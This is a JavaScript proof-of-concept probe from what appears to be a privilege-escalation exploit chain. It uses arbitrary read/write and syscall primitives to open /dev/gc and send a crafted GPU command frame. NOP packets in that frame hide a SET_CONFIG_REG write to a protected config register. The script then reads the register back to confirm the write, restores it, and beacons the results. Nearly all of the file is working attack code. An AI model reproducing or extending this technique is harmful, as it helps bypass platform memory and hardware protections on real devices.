// probe287 (v3) — minimal P9: frame-open raw config write, then restore.
// Cold-boot required: probe286 left CB_COLOR0_BASE poisoned in the global
// clearstate; a soft restart may not clear it.
// R0: open("/dev/gc", O_RDWR)
// R1: 0x40108129 read TF regs (0x2278/0x226e/0x2262) -> original
// R2: 0xc0488131 frame-open, shaped 11-dword vmid-0 block:
//       NOP,NOP,NOP(1)[forced], SET_CONFIG_REG(2){0x278,0xAB}, NOP(3)
//     -> writes config reg 0x2278 = 0xAB through the raw ring slot.
// R3: 0x40108129 read back  -> top byte 0xAB proves ring->config
// R4: 0x80048128 restore original 0x2278/0x226e/0x2262
// Nothing is fetched from memory; failures should be gate/EINVAL, not faults.
globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;

const P287_READ = 0x40108129;
const P287_WRITE = 0x80048128;
const P287_FRAME = 0xc0488131;

let P287_path = 0, P287_ro1 = 0, P287_ro2 = 0, P287_wr = 0, P287_frame = 0;
let P287_fd = -1;
let P287_origA = 0, P287_origS = 0;
let P287_ret = [-2, -2, -2, -2];
let P287_err = [-2, -2, -2, -2];
let P287_fraA = 0, P287_fraS = 0;

function P287_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P287_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P287_read_errno(ptrBig) {
  if (ptrBig === null || ptrBig <= 0n || ptrBig > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  try { return read_uint32(read_memory(Number(ptrBig), 4, 'P287_E'), 0); } catch (e) { return -3; }
}
function P287_rd64(addr) {
  const base = native_context.stage.backing;
  const lo = stage_view.getUint32(addr - base, true);
  const hi = stage_view.getUint32(addr - base + 4, true);
  return BigInt(lo >>> 0) | (BigInt(hi >>> 0) << 32n);
}
function P287_rd32(addr) {
  const base = native_context.stage.backing;
  return stage_view.getUint32(addr - base, true) >>> 0;
}
function P287_set_wr(a, size) {
  write64(P287_wr, a);
  write32(P287_wr + 8, size);
  write32(P287_wr + 0xc, 0);
}
function poc_prepare() {
  P287_path = P287_str('/dev/gc');
  P287_ro1 = malloc(0x10);
  P287_ro2 = malloc(0x10);
  P287_wr = malloc(0x10);
  P287_frame = malloc(0x48);
  for (let i = 0; i < 0x48; i++) write8(P287_frame + i, 0);
  write32(P287_frame + 0x30, 0x80000000); // idx0 NOP
  write32(P287_frame + 0x34, 0x80000000); // idx1 NOP
  write32(P287_frame + 0x38, 0xc0011000); // idx2 PACKET3_NOP count1 -> absorbs idx3
  write32(P287_frame + 0x3c, 0);          // idx3 forced
  write32(P287_frame + 0x04, 0xc0026800); // idx4 SET_CONFIG_REG count2
  write32(P287_frame + 0x08, 0x278);      // idx5 0x2278 - 0x2000
  write32(P287_frame + 0x0c, 0xab);       // idx6 value
  write32(P287_frame + 0x10, 0xc0031000); // idx7 PACKET3_NOP count3 -> absorbs idx8..10
  write32(P287_frame + 0x14, 0);          // idx8
  write32(P287_frame + 0x18, 0);          // idx9
  write32(P287_frame + 0x1c, 0);          // idx10 forced
  write32(P287_frame + 0x00, 0);          // pipe0
  write32(P287_frame + 0x44, 0);          // no extra vmid-tagged IB
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P287_path, 2], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const plan = [];
  if (round === 1) {
    plan.push({ rax: 54, address: t.syscall_wrapper, args: [P287_fd, P287_READ, P287_ro1], tag: 'read0' });
  } else if (round === 2) {
    plan.push({ rax: 54, address: t.syscall_wrapper, args: [P287_fd, P287_FRAME, P287_frame], tag: 'frame' });
  } else if (round === 3) {
    plan.push({ rax: 54, address: t.syscall_wrapper, args: [P287_fd, P287_READ, P287_ro2], tag: 'readF' });
  } else {
    P287_set_wr(P287_origA, P287_origS);
    plan.push({ rax: 54, address: t.syscall_wrapper, args: [P287_fd, P287_WRITE, P287_wr], tag: 'restore' });
  }
  plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return plan;
}
function poc_done() {
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    const v = P287_prev(1);
    P287_fd = v === null ? -1 : Number(v);
    return false;
  }
  P287_ret[round - 1] = P287_prev(1) === null ? -2 : Number(P287_prev(1));
  P287_err[round - 1] = P287_read_errno(P287_prev(2));
  if (round === 1) { P287_origA = P287_rd64(P287_ro1); P287_origS = P287_rd32(P287_ro1 + 8); }
  if (round === 3) { P287_fraA = P287_rd64(P287_ro2); P287_fraS = P287_rd32(P287_ro2 + 8); }
  return round + 1 >= 5;
}
function poc_finish() {
  const hx = (v) => '0x' + v.toString(16);
  beacon('P287', `fd=${P287_fd}` +
    `|orig=${P287_ret[0]}/e${P287_err[0]}:${hx(P287_origA)}/${hx(BigInt(P287_origS))}` +
    `|frame=${P287_ret[1]}/e${P287_err[1]}` +
    `|fra=${P287_ret[2]}/e${P287_err[2]}:${hx(P287_fraA)}/${hx(BigInt(P287_fraS))}` +
    `|restore=${P287_ret[3]}/e${P287_err[3]}`);
}
